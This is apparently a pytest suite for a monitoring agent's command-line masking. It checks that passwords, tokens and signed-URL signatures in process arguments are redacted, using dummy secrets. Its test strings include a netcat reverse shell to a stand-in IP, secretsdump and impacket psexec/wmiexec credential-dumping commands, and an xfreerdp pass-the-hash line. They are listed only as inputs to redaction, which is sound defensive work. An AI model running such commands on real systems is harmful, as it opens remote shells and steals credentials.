"""Audit #70: secrets passed as separate argv elements must be masked before a command line leaves the host."""

from __future__ import annotations

import socket
from collections import namedtuple
from contextlib import contextmanager
from types import SimpleNamespace
from typing import Any

import psutil
import pytest

from tokiwa.config import AgentSettings
from tokiwa.copilot.tools import event_brief
from tokiwa.db.models.telemetry import EventRow
from tokiwa.sensors.cmdline import _BY_NAME, _RULES, MASK, mask_argv, tokiwa_command
from tokiwa.sensors.host import HostSensor
from tokiwa.util import utcnow

SECRET = "S3cr3tPass"

# The audit's evidence list plus the neighbouring forms of the same tools.
LEAKS = [
    "mysql -u root -pS3cr3tPass db",
    "mysqldump -uroot -p'S3cr3tPass' app",
    "redis-server --requirepass S3cr3tPass",
    "redis-cli -a S3cr3tPass ping",
    "sshpass -p S3cr3tPass ssh root@10.0.0.1",
    "curl -u admin:S3cr3tPass https://10.0.0.9/",
    "curl --user=admin:S3cr3tPass https://10.0.0.9/",
    "app --db-password S3cr3tPass",
    "node server.js --api-key S3cr3tPass",
    "app --passphrase=S3cr3tPass",
    "ARTEX_KEY=S3cr3tPass ./run",
    "docker run -e STRIPE_KEY=S3cr3tPass img",
    "redis-cli -u redis://:S3cr3tPass@10.0.0.2:6379",
    "smbclient //fs/share -U admin%S3cr3tPass",
    "openssl enc -aes256 -k S3cr3tPass -passin pass:S3cr3tPass",
    "mongosh -u app -p S3cr3tPass",
    "tool --auth-token S3cr3tPass --client-secret S3cr3tPass",
    # signed URLs (decided 2026-12-08): the signature makes the URL usable until it expires
    "curl 'https://b.s3.amazonaws.com/f?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Signature=S3cr3tPass'",
    "curl https://b.s3.amazonaws.com/f?AWSAccessKeyId=AKIDEXAMPLE&Expires=1&Signature=S3cr3tPass",
    "wget https://acct.blob.core.windows.net/c/f?sv=2022-11-02&sig=S3cr3tPass&se=2026-12-31",
    'curl "https://storage.googleapis.com/b/o?X-Goog-Signature=S3cr3tPass#frag"',
    # issue #247 (option A): positional / program-specific forms. Dummy values only.
    "ldapsearch -x -D cn=admin,dc=ex -w S3cr3tPass -b dc=ex",
    "ldapwhoami -x -wS3cr3tPass",
    "ldappasswd -x -D cn=admin,dc=ex -w S3cr3tPass -s S3cr3tPass uid=u,dc=ex",
    "rdesktop -u admin -p S3cr3tPass 10.0.0.9",
    "psexec \\\\10.0.0.9 -u admin -p S3cr3tPass cmd",
    "docker login -u bot -p S3cr3tPass registry.example",
    "docker -H tcp://10.0.0.9:2375 login -u bot -p S3cr3tPass registry.example",
    "sudo docker --context prod login registry.example -u bot -p S3cr3tPass",
    "lftp -u bot,S3cr3tPass ftp.example",
    "keytool -list -keystore ks.jks -storepass S3cr3tPass",
    "keytool -importkeystore -srcstorepass S3cr3tPass -deststorepass S3cr3tPass -destkeypass S3cr3tPass",
    "jarsigner -keystore k.jks -storepass S3cr3tPass -keypass S3cr3tPass app.jar alias",
    "xfreerdp /u:admin /p:S3cr3tPass /v:10.0.0.9",
    "xfreerdp /u:admin /pth:S3cr3tPass /v:10.0.0.9",
    "htpasswd -b /etc/nginx/.htpasswd admin S3cr3tPass",
    "htpasswd -nb admin S3cr3tPass",
    "htpasswd -bBC 10 /etc/nginx/.htpasswd admin S3cr3tPass",
    "bash -c htpasswd -b /etc/pw admin S3cr3tPass && echo ok",
    "sqlplus scott/S3cr3tPass@orcl",
    "sqlplus -S scott/S3cr3tPass@//db.example:1521/svc @report.sql",
    'sqlplus "sys/S3cr3tPass as sysdba"',
    "net use \\\\fs\\share S3cr3tPass /user:admin",
    "net use Z: \\\\fs\\share S3cr3tPass /user:CORP\\admin",
    "C:\\Windows\\System32\\NET.EXE USE \\\\fs\\share S3cr3tPass",
    "secretsdump.py CORP/admin:S3cr3tPass@10.0.0.9",
    "python3 /opt/impacket/examples/psexec.py admin:S3cr3tPass@10.0.0.9 whoami",
    "impacket-wmiexec -hashes :aad3b435 CORP/admin:S3cr3tPass@10.0.0.9",
    # program names are normalised: path, case, .exe
    "C:\\Tools\\PsExec64.exe \\\\10.0.0.9 -u admin -p S3cr3tPass cmd",
    "PsExec.exe \\\\10.0.0.9 -u admin -p S3cr3tPass cmd",
    "/usr/bin/ldapsearch -x -w S3cr3tPass",
]


@pytest.mark.parametrize("line", LEAKS)
def test_secret_values_are_masked(line: str) -> None:
    out = mask_argv(line)
    assert SECRET not in out
    assert MASK in out or "[REDACTED:cred]" in out
    assert out.split(" ", 1)[0] == line.split(" ", 1)[0] or line.startswith("ARTEX_KEY")  # program kept
    assert mask_argv(out) == out  # idempotent


@pytest.mark.parametrize(
    "line",
    [
        "ssh -p 2222 -i /root/.ssh/id_rsa user@host",  # -p is a port outside the listed programs
        "nc -lvp 4444",
        "nc -e /bin/sh 203.0.113.66 4444",
        "docker run -p 80:80 img:1.25@sha256:abcd",
        "mysql -p db",  # bare -p prompts; ``db`` is the database
        "/usr/sbin/mysqld --defaults-file=/etc/mysql/my.cnf",
        "mongod --auth --bind_ip 0.0.0.0",
        "app --token-file /run/secrets/t --password-file=/run/secrets/p --os-auth-url https://keystone/v3",
        "app --password /run/secrets/db",  # a path is what detection needs
        "docker login -u bot --password-stdin registry.example.com",
        "nginx -g daemon off;",
        "python3 -m http.server 8000",
        "env PATH=/usr/bin HOME=/root bash -i",
        # only signature-type query names are masked: key= (honeytokens) and code= stay, so do look-alike names
        "curl https://maps.example/api?key=k1&code=JP&design=sig&signed=1&sig_alg=hs256",
        # issue #247: the same short options of programs that are not in the rules, and ports of the listed ones
        "docker run -p 8080:80 nginx:1.25",
        "docker -H tcp://10.0.0.9:2375 run -p 8080:80 nginx",
        "docker --context prod run -d -p 8080:80 --name web img",
        "docker run img login -p 5",  # ``login`` is not the subcommand here
        "docker login -u bot --password-stdin registry.example",
        "ssh -p 2222 user@host",
        "nc -w 3 203.0.113.9 80",
        "ping -w 5 203.0.113.9",
        "scp -P 2222 f user@host:/tmp",
        "ldapsearch -x -H ldap://10.0.0.9 -p 389 -W -D cn=admin,dc=ex",  # -p is a port, -W prompts
        "rsync -e 'ssh -p 2222' a b",
        "lftp -u bot ftp.example",  # no password given
        "keytool -list -keystore /etc/ssl/ks.jks -storepass:env STOREPW",
        "keytool -list -keystore ks.jks -storepass:file /run/secrets/sp",
        "keytool -list -keystore ks.jks -storepass /run/secrets/sp",  # a path is kept
        "xfreerdp /u:admin /v:10.0.0.9:3390 /sec:nla +clipboard",
        "htpasswd -c /etc/nginx/.htpasswd admin",  # prompts for the password
        "htpasswd -D /etc/nginx/.htpasswd admin",
        "htpasswd -i /etc/nginx/.htpasswd admin",
        "htpasswd -b",
        "sqlplus / as sysdba",
        "sqlplus /nolog",
        "sqlplus -s @/opt/sql/run.sql a/b",
        "sqlplus scott@orcl",
        "sqlplus -S /@orcl @/opt/sql/run.sql",
        "net use Z: /delete",
        "net use \\\\fs\\share * /user:admin",
        "net use \\\\fs\\share /delete",
        "net user admin /domain",
        "net rpc share list -S 10.0.0.9",
        "secretsdump.py -hashes aad3b435:31d6cfe0 CORP/admin@10.0.0.9",
        "secretsdump.py -k -no-pass CORP/admin@dc.corp.example",
        # image refs with a digest are not impacket targets, for any program that is not listed
        "docker pull repo/img:tag@sha256:0123456789abcdef0123456789abcdef",
        "skopeo copy docker://repo/img:1.2@sha256:0123456789abcdef x",
        "crane digest registry.example/team/img:v1@sha256:0123456789abcdef",
        "psexec.sh admin:notmasked@host",
    ],
)
def test_ports_paths_and_programs_survive(line: str) -> None:
    assert mask_argv(line) == line


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("lftp -u bot,S3cr3tPass ftp.example", f"lftp -u bot,{MASK} ftp.example"),
        ("lftp -ubot,S3cr3tPass ftp.example", f"lftp -ubot,{MASK} ftp.example"),
        ("ldapsearch -x -D cn=admin -w S3cr3tPass", f"ldapsearch -x -D cn=admin -w {MASK}"),
        ("ldapsearch -x -wS3cr3tPass -b dc=ex", f"ldapsearch -x -w{MASK} -b dc=ex"),
        ("xfreerdp /u:admin /p:S3cr3tPass /v:h", f"xfreerdp /u:admin /p:{MASK} /v:h"),
        ("xfreerdp /u:a /p:'S3cr3tPass' /v:h", f"xfreerdp /u:a /p:{MASK} /v:h"),
        ("sqlplus scott/S3cr3tPass@orcl", f"sqlplus scott/{MASK}@orcl"),
        ("sqlplus scott/S3cr3tPass@//h:1521/svc", f"sqlplus scott/{MASK}@//h:1521/svc"),
        ('sqlplus scott/"p@ss"@orcl', f"sqlplus scott/{MASK}@orcl"),
        ("sqlplus scott/S3cr3tPass", f"sqlplus scott/{MASK}"),
        ("htpasswd -nb admin S3cr3tPass", f"htpasswd -nb admin {MASK}"),
        ("htpasswd -vb /etc/pw admin S3cr3tPass", f"htpasswd -vb /etc/pw admin {MASK}"),
        ("htpasswd -b -c /etc/pw admin S3cr3tPass", f"htpasswd -b -c /etc/pw admin {MASK}"),
        ("htpasswd -bD /etc/pw admin", "htpasswd -bD /etc/pw admin"),  # delete: the last argument is the user
        (
            "bash -c htpasswd -b /etc/pw u S3cr3tPass; echo ok",
            f"bash -c htpasswd -b /etc/pw u {MASK}; echo ok",
        ),
        ("net use \\\\fs\\share S3cr3tPass /user:a", f"net use \\\\fs\\share {MASK} /user:a"),
        ("net use \\\\fs\\share /user:a S3cr3tPass", f"net use \\\\fs\\share /user:a {MASK}"),
        ("net use \\\\fs\\mysql S3cr3tPass", f"net use \\\\fs\\mysql {MASK}"),  # share named like a program
        ("secretsdump.py CORP/admin:S3cr3tPass@10.0.0.9", f"secretsdump.py CORP/admin:{MASK}@10.0.0.9"),
        ("impacket-smbclient admin:p@ss@10.0.0.9", f"impacket-smbclient admin:{MASK}@10.0.0.9"),  # last @
        ("docker login -pS3cr3tPass registry.example", f"docker login -p{MASK} registry.example"),
        (
            "docker -H ssh://u@h --config /tmp/c login -u bot -p S3cr3tPass r.example",
            f"docker -H ssh://u@h --config /tmp/c login -u bot -p {MASK} r.example",
        ),
        ("keytool -list -storepass S3cr3tPass -v", f"keytool -list -storepass {MASK} -v"),
        ("keytool -list -storepass=S3cr3tPass", f"keytool -list -storepass={MASK}"),
    ],
)
def test_only_the_secret_part_is_masked(line: str, expected: str) -> None:
    out = mask_argv(line)
    assert out == expected
    assert mask_argv(out) == out


@pytest.mark.parametrize(
    "program",
    [
        "psexec",
        "psexec.exe",
        "PsExec.exe",
        "PSEXEC64.EXE",
        "C:\\Tools\\PsExec64.exe",
        '"C:\\Tools\\PsExec64.exe"',
        "/opt/sysinternals/psexec",
    ],
)
def test_program_names_are_normalised(program: str) -> None:
    assert mask_argv(f"{program} \\\\h -u admin -p {SECRET} cmd") == f"{program} \\\\h -u admin -p {MASK} cmd"


def test_each_program_name_belongs_to_one_rule() -> None:
    """``_BY_NAME`` silently lets a later rule win; two rules for one name would drop the first one's options."""
    assert len(_BY_NAME) == sum(len(r.names) for r in _RULES)
    assert all(name == name.lower() for name in _BY_NAME)  # ``_program`` lower-cases the token it looks up


def test_a_shell_separator_ends_the_rules_of_the_previous_command() -> None:
    out = mask_argv(f"bash -c htpasswd -b /etc/pw u {SECRET} | tee log && ssh -p 22 h")
    assert out == f"bash -c htpasswd -b /etc/pw u {MASK} | tee log && ssh -p 22 h"
    assert (
        mask_argv("redis-cli -a && echo -a x") == "redis-cli -a && echo -a x"
    )  # nothing to take as the value


def test_wrapped_command_gets_its_own_rules() -> None:
    out = mask_argv(["sshpass", "-p", SECRET, "ssh", "-p", "2222", "root@10.0.0.1"])
    assert out == f"sshpass -p {MASK} ssh -p 2222 root@10.0.0.1"


def test_argv_elements_with_spaces_are_scanned() -> None:
    out = mask_argv(["bash", "-c", f"mysql -uroot -p{SECRET} db && echo ok"])
    assert SECRET not in out and out.startswith("bash -c mysql -uroot -p")


_sconn = namedtuple("_sconn", ["fd", "family", "type", "laddr", "raddr", "status", "pid"])


class _Proc:
    def __init__(self, info: dict[str, Any]) -> None:
        self._info = info

    @contextmanager
    def oneshot(self) -> Any:
        yield

    def __getattr__(self, name: str) -> Any:
        return lambda: self._info[name]


def fake_psutil(procs: dict[int, dict[str, Any]]) -> SimpleNamespace:
    sockets = [_sconn(3, socket.AF_INET, socket.SOCK_STREAM, ("0.0.0.0", 6379), (), "LISTEN", 7)]
    return SimpleNamespace(
        net_connections=lambda kind="inet": sockets,
        net_if_addrs=lambda: {},
        Process=lambda pid: _Proc(procs[pid]),
        process_iter=lambda: [],
        AccessDenied=psutil.AccessDenied,
        NoSuchProcess=psutil.NoSuchProcess,
        ZombieProcess=psutil.ZombieProcess,
    )


def _proc_table(cmdline: list[str]) -> dict[int, dict[str, Any]]:
    return {
        7: {"name": "redis-server", "exe": "/usr/bin/redis-server", "cmdline": cmdline, "username": "redis"}
    }


def test_host_sensor_withholds_cmdline_by_default_and_masks_it_when_enabled() -> None:
    procs = _proc_table(["/usr/bin/redis-server", "*:6379", "--requirepass", SECRET])
    sensor = HostSensor(
        "s",
        "h",
        ephemeral_range=(32768, 60999),
        send_cmdline=True,
        psutil_module=fake_psutil(procs),
    )
    proc = sensor.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.name == "redis-server" and proc.exe == "/usr/bin/redis-server"
    assert proc.cmdline == f"/usr/bin/redis-server *:6379 --requirepass {MASK}"

    # Audit #215: off by default, in the sensor and in the agent settings.
    default = HostSensor("s", "h", ephemeral_range=(32768, 60999), psutil_module=fake_psutil(procs))
    proc = default.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.cmdline is None and proc.name == "redis-server"
    assert AgentSettings().send_cmdline is False


def test_copilot_event_brief_masks_cmdline_from_older_agents() -> None:
    row = EventRow(
        id="e1",
        timestamp=utcnow(),
        kind="connection",
        dataset="host.connections",
        data={"process": {"pid": 7, "name": "redis-cli", "cmdline": f"redis-cli -a {SECRET} ping"}},
    )
    brief = event_brief(row)
    assert brief["process"]["name"] == "redis-cli"
    assert SECRET not in brief["process"]["cmdline"]


# --- issue #214: TOKIWA's own API tokens and processes -------------------------------------------------------------
# Built at run time (no token-shaped literal in the repository for secret scanners to flag).
TKW = "tkw_" + "Ab3-_" * 8 + "xyz"  # the shape of generate_api_token(): tkw_ + 43 URL-safe characters


@pytest.mark.usefixtures("settings")
@pytest.mark.parametrize(
    "text",
    [
        f"tokiwa gate run --token {TKW}",
        f"curl -H 'X-Tokiwa-Token: {TKW}' http://tokiwa:8788/api/v1/ingest",
        f"agent started with TOKIWA_AGENT__INGEST_TOKEN={TKW} (copied from the docs)",
        f"token was ({TKW}).",
    ],
)
def test_redact_text_masks_tokiwa_api_tokens(text: str) -> None:
    from tokiwa.llm.redact import redact_text

    out = redact_text(text) or ""
    assert TKW not in out and TKW[4:] not in out
    assert "[REDACTED:" in out


@pytest.mark.usefixtures("settings")
def test_redact_text_keeps_the_display_prefix_and_unrelated_words() -> None:
    from tokiwa.llm.redact import redact_text

    text = "token tkw_Ab3-_A (prefix shown in the UI), mytkw_value, tkw_short"
    assert redact_text(text) == text


@pytest.mark.parametrize(
    ("argv", "expected"),
    [
        (["tokiwa", "gate", "run", "--token", TKW], "tokiwa gate run [arguments withheld]"),
        (["/app/.venv/bin/tokiwa", "serve", "--port", "8788"], "tokiwa serve [arguments withheld]"),
        (
            ["/app/.venv/bin/python3", "/app/.venv/bin/tokiwa", "agent", "run", f"--token={TKW}"],
            "tokiwa agent run [arguments withheld]",
        ),
        (
            ["python3.12", "-u", "-X", "dev", "-m", "tokiwa", "gate", "run"],
            "tokiwa gate run [arguments withheld]",
        ),
        (["python", "-mtokiwa.cli", "serve"], "tokiwa serve [arguments withheld]"),
        (
            ["C:\\Python312\\python.exe", "C:\\venv\\Scripts\\tokiwa.exe", "gate"],
            "tokiwa gate [arguments withheld]",
        ),
        (["tokiwa", "--token", TKW], "tokiwa [arguments withheld]"),
        (f"tokiwa gate run --token {TKW}", "tokiwa gate run [arguments withheld]"),
    ],
)
def test_tokiwa_processes_are_reported_without_arguments(argv: list[str] | str, expected: str) -> None:
    assert tokiwa_command(argv) == expected


@pytest.mark.parametrize(
    "argv",
    [
        ["python3", "app.py", "--token", "x"],
        ["python3", "-c", "import tokiwa"],
        ["python3", "-m", "tokiwa_fork"],
        ["python3", "-m", "uvicorn", "tokiwa.api.app:create_app"],
        ["/usr/bin/tokiwa-backup", "--all"],
        ["nginx", "-g", "daemon off;"],
        [],
    ],
)
def test_other_processes_are_not_tokiwa(argv: list[str]) -> None:
    assert tokiwa_command(argv) is None


@pytest.mark.usefixtures("settings")
def test_host_sensor_withholds_tokiwas_own_arguments() -> None:
    procs = {7: {"name": "tokiwa", "exe": "/app/.venv/bin/python3.12", "username": "tokiwa"}}
    procs[7]["cmdline"] = [
        "/app/.venv/bin/python3",
        "/app/.venv/bin/tokiwa",
        "gate",
        "run",
        "--upstream-token",
        TKW,
    ]
    sensor = HostSensor(
        "s", "h", ephemeral_range=(32768, 60999), send_cmdline=True, psutil_module=fake_psutil(procs)
    )
    proc = sensor.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.name == "tokiwa" and proc.exe == "/app/.venv/bin/python3.12"
    assert proc.cmdline == "tokiwa gate run [arguments withheld]"
